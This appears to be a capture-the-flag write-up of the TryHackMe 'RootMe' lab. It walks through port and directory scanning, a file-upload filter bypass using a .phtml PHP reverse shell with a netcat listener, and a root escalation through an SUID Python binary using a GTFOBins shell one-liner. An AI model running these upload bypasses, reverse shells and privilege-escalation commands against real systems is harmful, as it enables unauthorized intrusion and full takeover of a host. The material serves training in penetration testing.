# [RootMe](https://tryhackme.com/room/rrootme)

## Enumeration

### Q: 'Scan the machine, how many ports are open?'

```
sudo nmap $IP -p- -T5 --verbose
```

```
PORT STATE SERVICE
22/tcp open ssh
80/tcp open http
```

2 ports are open.

### Q: 'What version of Apache is running?'

```
sudo nmap $IP -p 22,80 -sV -sC
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 e9:4e:39:8e:d0:d4:e1:ef:ef:a5:b2:58:e0:24:3c:f3 (RSA)
|   256 95:a4:f3:a0:fe:29:46:62:5c:ed:4c:dc:46:e6:ff:8d (ECDSA)
|_  256 96:7e:f4:3f:11:6d:f9:18:b3:e9:28:dd:20:36:d9:82 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: HackIT - Home
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Version 2.4.41 of Apache is running.

### Q: 'What service is running on port 22?'

SSH is running on port 22.

### Q: 'What is the hidden directory?'

```

gobuster dir -u $IP -w ~/.local/share/wordlists/dirb/common.txt -X ~/.local/share/wordlists/my/extensions.txt -r
```

```
css                  (Status: 200) [Size: 1126]
index.php            (Status: 200) [Size: 616]
index.php            (Status: 200) [Size: 616]
js                   (Status: 200) [Size: 959]
panel                (Status: 200) [Size: 732]
uploads              (Status: 200) [Size: 948]
```

The hidden directory is `/panel/`.

### Getting a shell (`user.txt`)

I browsed to the web page on port 80 and was greeted by a page presenting the challenge ('Can you root me?'). The page source did not reveal anything.

The `css` and `js` directories did not contain anything relevant.

`panel`, however, contained a file upload form. `uploads` was an empty directory.

I tried to upload a simple text file and it was accepted, giving me a URL to view it. It had been uploaded to the `uploads` directory.

Next, I tried to upload [a PHP reverse shell](https://pentestmonkey.net/tools/web-shells/php-reverse-shell), but it was rejected with a message saying that PHP files were disallowed. I changed the file extension to `.txt`, and this was accepted. I need some alternative PHP file extension.

I found [this website](https://vulp3cula.gitbook.io/hackers-grimoire/exploitation/web-application/file-upload-bypass) that described other file extensions I could use to bypass this restriction. I tried `.phtml` which worked. I executed `nc -n -l 9001` on my machine to listen for a connection, then navigated to the URL of the uploaded file. Then, I successfully got a reverse shell.

Let's run some commands:

```
$ whoami
www-data
$ cd /var/www
$ ls
html
user.txt
$ cat user.txt
...
```

That was very easy. We've got the first flag.

### Q: 'Search for files with SUID permission, which file is weird?'

We're looking for an answer that looks like `/***/***/******`.

Let's see what qualifies the first directory:

```
ls -al | grep " ...$"
```

```
drwxr-xr-x   2 root root      12288 Aug 10  2025 bin
drwxr-xr-x  16 root root       3920 Jul 19 17:56 dev
drwxr-xr-x 109 root root      12288 Jul 19 17:56 etc
drwxr-xr-x  24 root root       4096 Aug 10  2025 lib
drwxr-xr-x   2 root root       4096 Feb  3  2020 mnt
drwxr-xr-x   2 root root       4096 Feb  3  2020 opt
drwxr-xr-x  31 root root       1000 Jul 19 18:48 run
drwxr-xr-x   2 root root       4096 Feb  3  2020 srv
dr-xr-xr-x  13 root root          0 Jul 19 17:56 sys
drwxrwxrwt   2 root root       4096 Jul 19 19:18 tmp
drwxr-xr-x  11 root root       4096 Aug 10  2025 usr
drwxr-xr-x  14 root root       4096 Aug  4  2020 var
```

We will have to go a directory deeper which makes `/bin` unlikely. It won't be `/dev`. It won't be `mnt`.

Let's see:

```
ls -al /usr/bin | grep "^...s"
```

```
-rwsr-sr-x  1 daemon daemon     55560 Nov 12  2018 at
-rwsr-xr-x  1 root   root       85064 Feb  6  2024 chfn
-rwsr-xr-x  1 root   root       53040 Feb  6  2024 chsh
-rwsr-xr-x  1 root   root       88464 Feb  6  2024 gpasswd
-rwsr-xr-x  1 root   root       45648 Feb  6  2024 newgidmap
-rwsr-xr-x  1 root   root       44784 Feb  6  2024 newgrp
-rwsr-xr-x  1 root   root       41552 Feb  6  2024 newuidmap
-rwsr-xr-x  1 root   root       68208 Feb  6  2024 passwd
-rwsr-xr-x  1 root   root       31032 Feb 21  2022 pkexec
-rwsr-xr-x  1 root   root     3657904 Dec  9  2024 python2.7
-rwsr-xr-x  1 root   root      166056 Apr  4  2023 sudo
```

It took me some time to figure out, but the answer is `/usr/bin/python` (not `usr/bin/python2.7`).

Next, I took a look at [GTFOBins](https://gtfobins.org/gtfobins/), a resource containing a list of functions of Unix-like executables to escalate privileges.

Let's use this payload from the 'Python' section under the 'Shell' heading on the 'SUID' tab:

```
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

Result:

```
# whoami
root
# cd /root
# ls
root.txt
snap
# cat root.txt
...
```

Now, we have the final flag.
